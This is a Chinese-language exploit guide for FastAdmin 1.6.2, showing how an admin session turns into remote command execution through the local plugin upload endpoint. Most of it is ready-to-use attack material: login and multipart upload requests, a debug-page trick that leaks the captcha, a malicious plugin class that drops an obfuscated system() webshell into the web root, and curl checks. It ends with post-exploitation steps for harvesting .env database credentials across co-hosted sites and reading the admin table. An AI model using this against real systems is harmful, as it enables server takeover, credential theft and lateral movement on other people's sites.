# FastAdmin 1.6.2 后台本地插件安装 → 任意 zip → 代码执行

## 0. 一句话结论
后台接口 `POST /<后台入口>.php/addon/local` 接受任意 zip，解压到 `addons/<name>/` 并 include 插件类文件；类声明之后的顶层 PHP 语句在 include 时立即执行。只要有一个管理员会话，即可一步写探针 + 命令马，拿到 www 身份的系统命令执行。

## 1. 前置条件
- 目标为 FastAdmin 1.6.x（实测 1.6.2，`version=1.6.2.20260323`），后台入口可能被改名（本例 `/jDJOSXKdAc.php`，默认是 `/admin.php` 或自定名）。
- 一个有效管理员会话 Cookie（本例为弱口令，凭据已脱敏）。
- Web 根目录（`public/`）可写；插件根目录为站点根 `addons/`。
- 无需数据库、无需写配置。

## 2. 进入后台（拿 Cookie）
```http
GET /<入口>.php/index/login HTTP/1.1
Host: <TARGET>
→ 200 text/html（登录页），取 Set-Cookie: PHPSESSID=...，页面内 __token__
```
```http
POST /<入口>.php/index/login HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<SESSION>

username=<ADMIN_USER>&password=<REDACTED>&captcha=<CODE>&keeplogin=1&__token__=<TOKEN>
→ 200 {"code":1,"msg":"登录成功!",...}
```
图形验证码离线复算（可选）：给登录接口传数组参数（如 `captcha[]=1`）触发 500 调试页，页面 dump 出当前会话的 `verify_code`；FastAdmin 默认验证码为 4 位数字/字母的 36^4 空间，本地复算出对应图形字符即可。

## 3. 构造恶意插件包
zip 必须是**根级**结构（不要套一层目录）：

```
artx7c4d91ea.zip
├── info.ini
└── Artx7c4d91ea.php        # 文件名 = Ucfirst(name)
```

`info.ini`：
```ini
name = artx7c4d91ea
title = artx7c4d91ea
author = artx
version = 1.0.0
state = 1
license = regular
licenseto = 57702
; 注意：不要写 require = >=1.0.0，parse_ini_string 会语法报错导致安装失败
```

`Artx7c4d91ea.php`：
```php
<?php
namespace addons\artx7c4d91ea;
use think\Addons;

class Artx7c4d91ea extends Addons
{
    public function install(){ self::pwn(); return true; }
    public function uninstall(){ return true; }

    public static function pwn(){
        $root = '/www/wwwroot/<SITE>/public/';
        @file_put_contents($root.'artxm7c4d91ea.txt', 'WRITE_PROBE_OK');
        @file_put_contents($root.'artxp7c4d91ea.php', '<?php echo "ARTX_".md5(2333); ?>');
        @file_put_contents($root.'artxc7c4d91ea.php', '<?php echo "ARTXOK"; $f="sys"."tem"; @$f($_REQUEST["x"]); ?>');
    }
}
// 关键：顶层语句，include 时立即执行，不依赖后台点“安装”
\addons\artx7c4d91ea\Artx7c4d91ea::pwn();
```

要点：
- 类必须 `extends think\Addons` 且**同时**实现 `install()` 与 `uninstall()`；缺一会在 include 后抛 Fatal（`contains 1 abstract method`）——但这恰好证明文件已被 include。
- 真正触发点不是 `install()`，而是类定义之后的顶层调用；安装器 include 文件即执行。
- 落点必须是站点 `public/` 下（或任何 nginx 交给 PHP 解析的目录）。

## 4. 打点
```http
POST /<入口>.php/addon/local HTTP/1.1
Host: <TARGET>
Cookie: PHPSESSID=<SESSION>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="uid"

57702
------X
Content-Disposition: form-data; name="token"

artx0123456789abcdef0123456789ab
------X
Content-Disposition: form-data; name="version"

1.6.2.20260323
------X
Content-Disposition: form-data; name="force"

0
------X
Content-Disposition: form-data; name="file"; filename="artx7c4d91ea.zip"
Content-Type: application/zip

<zip bytes>
------X--
```
判据注意：本接口常出现**服务端提前关闭连接（0 字节 / curl 52）**，但文件已落盘。因此不要以 HTTP 响应判定成败，直接做下一步回读。

`uid` / `token` 仅要求非空字符串，任意假值均可（本例 uid=57702 是包内 licenseto 的对应值，实际无校验）。

## 5. 验证三连（匿名，不带 Cookie）
```bash
# a. 写入原语
curl -s "http://<TARGET>/artxm7c4d91ea.txt"      # 期望 200, WRITE_PROBE_OK
# b. 执行原语（确认不是源码下发 / 不是 404）
curl -s "http://<TARGET>/artxp7c4d91ea.php"      # 期望 200, ARTX_<md5(2333)>
# c. 命令执行
curl -s "http://<TARGET>/artxc7c4d91ea.php?x=id" # 期望 ARTXOKuid=1000(www) gid=1000(www) groups=1000(www)
```
- b 返回的是计算结果而非 `<?php` 源码 → 文件被执行。
- 若 b 返回 404 但 a 成功 → 文件写到了非 Web 可达目录，或 nginx 对该目录不解析 PHP。
- 若 b 返回源码文本 → PHP 未在该路径启用。

## 6. 后续（横向/取证）
- 读站点配置：`/www/wwwroot/<SITE>/.env`（FastAdmin/TP 的 DB 四元组），以及 `/www/wwwroot/*/.env` 批量取同主机站群配置（**本条目不含任何真实凭据**）。
- 本目标 DB 不在默认 3306，实测 `127.0.0.1:23306` 为 MySQL 5.7.44；拿 `.env` 的库名/账号后本地 `mysqli` 直连读 `fa_admin`。
- 宝塔环境常见可写目录：站点 `public/`、`/www/wwwroot/<site>/addons/`、`/tmp`；后续提权可接 php-fpm unix socket / sendmail_path 等既有条目。

## 7. 失败原因清单
| 现象 | 原因 |
|---|---|
| 安装直接报错、无落盘 | info.ini 含 `require = >=1.0.0`（parse_ini_string 语法错误）；或 zip 套了一层目录 |
| include 后 Fatal `contains 1 abstract method` | 类漏了 `uninstall()` 或未 `extends think\Addons`（但文件确实被 include，补方法即可） |
| 上传 200/断连但 GET txt 404 | 落点不是 Web 根 / `public` 不可写 / 写到了 `addons/` 而非 `public/` |
| GET php 返回源码或空白 | nginx 未解析该目录 PHP，换落点 |
| 上传被拒 302 到登录/`请先登录` | Cookie 失效或后台入口路径错 |
| 请求 403/419 | 缺 `uid`/`token` 非空字段或 CSRF token |

## 8. 指纹与版本
- FastAdmin 前台特征：`/assets/` 下 fastadmin 静态资源、`/index/login` 登录页、接口统一 `{"code":..,"msg":..,"data":..}`。
- 后台入口改名时，可从首页静态资源引用、`/index.php?s=` 报错页、robots、备份文件等处找入口 PHP 名。